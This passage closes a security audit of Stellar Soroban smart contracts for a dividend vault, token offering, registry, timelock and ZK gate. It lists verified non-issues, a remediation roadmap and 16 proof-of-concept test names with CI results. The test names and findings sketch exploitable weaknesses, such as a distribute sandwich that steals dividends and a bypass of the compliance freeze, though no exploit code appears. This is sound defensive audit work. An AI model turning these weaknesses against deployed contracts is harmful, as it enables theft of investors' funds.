3. **`vault/src/lib.rs:130`:** `Vault::lock()` does not reject `token == usdc(&env)`. Mixing the USDC payout asset as a share `token` shares the same SAC balance between locked principal and dividend payouts; reject `token == usdc(&env)` with `Error::InvalidAmount`.

---

## Verified Non-Issues

The following areas were explicitly audited and found **sound** at commit `a519c23`:

- **ZK `address_hash` binding (`circuits/residence.circom:115-116`, `gate/src/fixtures/residence.rs`):** `VK_IC[4]` is non-zero (`0x122e38dd...`), confirming the Circom compiler retained the quadratic binding constraint and proofs cannot be front-run to another Stellar address.
- **Groth16 canonical field checks (`gate/src/lib.rs:318-323, 393-395`):** `nullifier`, `scope`, and `leaf` are checked strictly `< r` (`FR_MODULUS_BE`), blocking modular replay attacks (`nullifier + r`); `root` is checked against `Roots` which only holds Poseidon outputs (`< r`).
- **`vault` cross-pool USDC isolation:** Although `vault` accepts arbitrary `token` addresses, `distribute()` always pulls real `usdc(&env)` and each pool's `claim()` can never exceed that pool's own deposited USDC (`sum(owed) <= sum(deposited)`), so a spoofed `token` cannot drain another company's dividend pool.
- **`vault` partial unlock & empty-pool restart math:** `unlock()` settles matured `pending` before deducting `pending` then `active`, preserving prior settled `owed` while forfeiting current-period earnings on unlocked active shares; restarting with `start_period()` after all active shares unlock aligns `PeriodStart(token, pool.period)` with remaining pending positions' `pending_from`.
- **`offering` escrow solvency:** `finalize()` transitions `Open -> Succeeded | Failed` once; `take_contribution()` deletes `Contribution` before minting/refunding, preventing double claims or double refunds.

---

## Prioritized Remediation Roadmap

1. **Blockers before external audit / mainnet:** Fix **F-01** (authorize `vault` distributor), **F-02** (persist `ComplianceFrozen`), **F-03** (verify genuine SAC + lock classic issuer `--set-immutable --master-weight 0`), **F-06** (guard `registry::verify` to `Pending`), **F-07** (move `gate` admin behind `Timelock`, enforce `MIN_DELAY`/`MAX_DELAY`/`GRACE_PERIOD`, and update `deploy.sh` to wire `Timelock` on fresh/mainnet deployments), and **F-08** (explicit `MetSelfCertMinimum`).
2. **Pre-launch compliance & operational resilience:** Fix **F-04** (protect `vault` from `freeze_holder`/`clawback`), **F-05** (validate `unfreeze_holder`), **F-09** (long TTLs + constructor/admin bumps + keeper entrypoints / `RestoreFootprintOp` client handling), **F-10** (authorize `start_period`), **F-11** (reject zero-token truncation & check `max_raise` overflow), and **F-12** (credential revocation, `expiry`-clipped `eligible_until`, non-zero VK checks).
3. **Cleanup:** Address **F-13**, **F-14**, and **F-15**.

---

## Verification Evidence

All 16 new security-review unit tests were added to the existing Soroban test suites on branch [`poc/security-review-2026-12-17`](https://github.com/pnthuc/dvdnd/tree/poc/security-review-2026-12-17) and verified in GitHub Actions run [`49970608704`](https://github.com/pnthuc/dvdnd/actions/runs/49970608704) (`rustc 1.94.1`, `soroban-sdk 28.0.0`, `stellar-cli 28.1.0`):

| Crate | Passed | Failed | Ignored | Added Security Tests |
| :--- | ---: | ---: | ---: | :--- |
| `gate` | 19 | 0 | 1 (`wasm_cost`) | `poc_f09_gate_eligible_ttl_shorter_than_period`, `poc_f12_pre_reg_revoke_ineffective_past_now_and_degenerate_vk` |
| `offering` | 32 | 0 | 0 | `poc_f02_compliance_freeze_bypassed_by_authorize_and_claim`, `poc_f02_claim_during_lockup_rearms_release_over_compliance_freeze`, `poc_f03_non_sac_token_bypasses_fixed_supply`, `poc_f04_compliance_freeze_and_clawback_target_vault`, `poc_f05_unfreeze_authorizes_ineligible_past_holder_cap`, `poc_f08_small_holder_gains_permanent_506c_eligibility`, `poc_f09_offering_ttl_shorter_than_lockup`, `poc_f11_zero_token_truncation_loses_usdc` |
| `registry` | 5 | 0 | 0 | `poc_f06_verifier_unsuspends_and_overwrites_agreement` |
| `timelock` | 8 | 0 | 0 | `poc_f07_zero_delay_and_trailing_args_and_overflow_brick`, `poc_f09_timelock_call_ttl_shorter_than_delay` |
| `vault` | 9 | 0 | 0 | `poc_f01_permissionless_distribute_sandwich_steals_dividend`, `poc_f09_vault_period_start_ttl_short_and_unextended`, `poc_f10_first_claimer_front_runs_start_period`, `poc_f13_vault_rounding_dust_and_zombie_position` |
| **Total** | **73** | **0** | **1** | **16 executable Soroban PoC tests** |
